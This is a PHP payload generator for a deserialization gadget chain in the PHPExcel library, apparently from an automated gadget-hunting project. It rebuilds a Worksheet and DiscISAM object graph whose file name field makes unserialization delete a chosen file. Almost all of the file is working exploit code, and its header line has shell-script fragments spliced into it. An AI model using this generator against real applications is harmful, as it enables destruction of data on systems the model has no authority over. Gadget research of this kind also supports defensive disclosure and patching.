<?php
/**
 * PHP deserialization-chain payload generator
 * project: phpexcel  chain: fd-phpexcel-worksheet-discisam
 * chain: FD-4 PHPExcel->Worksheet->DiscISAM traversal unlink proof HUNT_FD_PHPEXCEL set -eu PROJ=$(CDPATH= cd -- "$(dirname "$0")/../.." && pwd) cd "$PROJ" PHP=/data/phpggc-hunt/bin/php
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-phpexcel-worksheet-discisam.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class PHPExcel {
    public $uniqueID;
    public $properties;
    public $security;
    public $workSheetCollection;
    public $calculationEngine;
    public $activeSheetIndex;
    public $namedRanges;
    public $cellXfSupervisor;
    public $cellXfCollection;
    public $cellStyleXfCollection;
    public $hasMacros;
    public $macrosCode;
    public $macrosCertificate;
    public $ribbonXMLData;
    public $ribbonBinObjects;
}

#[\AllowDynamicProperties]
class PHPExcel_Worksheet {
    public $parent;
    public $cellCollection;
    public $rowDimensions;
    public $defaultRowDimension;
    public $columnDimensions;
    public $defaultColumnDimension;
    public $drawingCollection;
    public $chartCollection;
    public $title;
    public $sheetState;
    public $pageSetup;
    public $pageMargins;
    public $headerFooter;
    public $sheetView;
    public $protection;
    public $styles;
    public $conditionalStylesCollection;
    public $cellCollectionIsSorted;
    public $breaks;
    public $mergeCells;
    public $protectedCells;
    public $autoFilter;
    public $freezePane;
    public $showGridlines;
    public $printGridlines;
    public $showRowColHeaders;
    public $showSummaryBelow;
    public $showSummaryRight;
    public $comments;
    public $activeCell;
    public $selectedCells;
    public $cachedHighestColumn;
    public $cachedHighestRow;
    public $rightToLeft;
    public $hyperlinkCollection;
    public $dataValidationCollection;
    public $tabColor;
    public $dirty;
    public $hash;
    public $codeName;
}

#[\AllowDynamicProperties]
class PHPExcel_CachedObjectStorage_DiscISAM {
    public $fileName;
    public $fileHandle;
    public $cacheDirectory;
    public $parent;
    public $currentObject;
    public $currentObjectID;
    public $currentCellIsDirty;
    public $cellCache;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('PHPExcel'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00PHPExcel\x00uniqueID", "\x00PHPExcel\x00properties", "\x00PHPExcel\x00security", "\x00PHPExcel\x00workSheetCollection", "\x00PHPExcel\x00calculationEngine", "\x00PHPExcel\x00activeSheetIndex", "\x00PHPExcel\x00namedRanges", "\x00PHPExcel\x00cellXfSupervisor", "\x00PHPExcel\x00cellXfCollection", "\x00PHPExcel\x00cellStyleXfCollection", "\x00PHPExcel\x00hasMacros", "\x00PHPExcel\x00macrosCode", "\x00PHPExcel\x00macrosCertificate", "\x00PHPExcel\x00ribbonXMLData", "\x00PHPExcel\x00ribbonBinObjects"];
setp($v1, "uniqueID", null);
setp($v1, "properties", null);
setp($v1, "security", null);
$v6 = (new \ReflectionClass('PHPExcel_Worksheet'))->newInstanceWithoutConstructor();
$v6->__props = ["\x00PHPExcel_Worksheet\x00parent", "\x00PHPExcel_Worksheet\x00cellCollection", "\x00PHPExcel_Worksheet\x00rowDimensions", "\x00PHPExcel_Worksheet\x00defaultRowDimension", "\x00PHPExcel_Worksheet\x00columnDimensions", "\x00PHPExcel_Worksheet\x00defaultColumnDimension", "\x00PHPExcel_Worksheet\x00drawingCollection", "\x00PHPExcel_Worksheet\x00chartCollection", "\x00PHPExcel_Worksheet\x00title", "\x00PHPExcel_Worksheet\x00sheetState", "\x00PHPExcel_Worksheet\x00pageSetup", "\x00PHPExcel_Worksheet\x00pageMargins", "\x00PHPExcel_Worksheet\x00headerFooter", "\x00PHPExcel_Worksheet\x00sheetView", "\x00PHPExcel_Worksheet\x00protection", "\x00PHPExcel_Worksheet\x00styles", "\x00PHPExcel_Worksheet\x00conditionalStylesCollection", "\x00PHPExcel_Worksheet\x00cellCollectionIsSorted", "\x00PHPExcel_Worksheet\x00breaks", "\x00PHPExcel_Worksheet\x00mergeCells", "\x00PHPExcel_Worksheet\x00protectedCells", "\x00PHPExcel_Worksheet\x00autoFilter", "\x00PHPExcel_Worksheet\x00freezePane", "\x00PHPExcel_Worksheet\x00showGridlines", "\x00PHPExcel_Worksheet\x00printGridlines", "\x00PHPExcel_Worksheet\x00showRowColHeaders", "\x00PHPExcel_Worksheet\x00showSummaryBelow", "\x00PHPExcel_Worksheet\x00showSummaryRight", "\x00PHPExcel_Worksheet\x00comments", "\x00PHPExcel_Worksheet\x00activeCell", "\x00PHPExcel_Worksheet\x00selectedCells", "\x00PHPExcel_Worksheet\x00cachedHighestColumn", "\x00PHPExcel_Worksheet\x00cachedHighestRow", "\x00PHPExcel_Worksheet\x00rightToLeft", "\x00PHPExcel_Worksheet\x00hyperlinkCollection", "\x00PHPExcel_Worksheet\x00dataValidationCollection", "\x00PHPExcel_Worksheet\x00tabColor", "\x00PHPExcel_Worksheet\x00dirty", "\x00PHPExcel_Worksheet\x00hash", "\x00PHPExcel_Worksheet\x00codeName"];
setp($v6, "parent", null);
$v8 = (new \ReflectionClass('PHPExcel_CachedObjectStorage_DiscISAM'))->newInstanceWithoutConstructor();
$v8->__props = ["\x00PHPExcel_CachedObjectStorage_DiscISAM\x00fileName", "\x00PHPExcel_CachedObjectStorage_DiscISAM\x00fileHandle", "\x00PHPExcel_CachedObjectStorage_DiscISAM\x00cacheDirectory", "\x00*\x00parent", "\x00*\x00currentObject", "\x00*\x00currentObjectID", "\x00*\x00currentCellIsDirty", "\x00*\x00cellCache"];
setp($v8, "fileName", "/data/phpggc-hunt/projects/phpexcel/exh/work/fd-phpexcel-worksheet-discisam-target.txt");
setp($v8, "fileHandle", 42);
setp($v8, "cacheDirectory", null);
setp($v8, "parent", null);
setp($v8, "currentObject", null);
setp($v8, "currentObjectID", null);
setp($v8, "currentCellIsDirty", true);
setp($v8, "cellCache", []);
setp($v6, "cellCollection", $v8);
setp($v6, "rowDimensions", []);
setp($v6, "defaultRowDimension", null);
setp($v6, "columnDimensions", []);
setp($v6, "defaultColumnDimension", null);
setp($v6, "drawingCollection", null);
setp($v6, "chartCollection", []);
setp($v6, "title", "hunt");
setp($v6, "sheetState", null);
setp($v6, "pageSetup", null);
setp($v6, "pageMargins", null);
setp($v6, "headerFooter", null);
setp($v6, "sheetView", null);
setp($v6, "protection", null);
setp($v6, "styles", []);
setp($v6, "conditionalStylesCollection", []);
setp($v6, "cellCollectionIsSorted", false);
setp($v6, "breaks", []);
setp($v6, "mergeCells", []);
setp($v6, "protectedCells", []);
setp($v6, "autoFilter", null);
setp($v6, "freezePane", "");
setp($v6, "showGridlines", true);
setp($v6, "printGridlines", false);
setp($v6, "showRowColHeaders", true);
setp($v6, "showSummaryBelow", true);
setp($v6, "showSummaryRight", true);
setp($v6, "comments", []);
setp($v6, "activeCell", "A1");
setp($v6, "selectedCells", "A1");
setp($v6, "cachedHighestColumn", "A");
setp($v6, "cachedHighestRow", 1);
setp($v6, "rightToLeft", false);
setp($v6, "hyperlinkCollection", []);
setp($v6, "dataValidationCollection", []);
setp($v6, "tabColor", null);
setp($v6, "dirty", true);
setp($v6, "hash", null);
setp($v6, "codeName", null);
setp($v1, "workSheetCollection", [0 => $v6]);
setp($v1, "calculationEngine", null);
setp($v1, "activeSheetIndex", 0);
setp($v1, "namedRanges", []);
setp($v1, "cellXfSupervisor", null);
setp($v1, "cellXfCollection", []);
setp($v1, "cellStyleXfCollection", []);
setp($v1, "hasMacros", false);
setp($v1, "macrosCode", null);
setp($v1, "macrosCertificate", null);
setp($v1, "ribbonXMLData", null);
setp($v1, "ribbonBinObjects", null);

echo hunt_ws($v1);
}
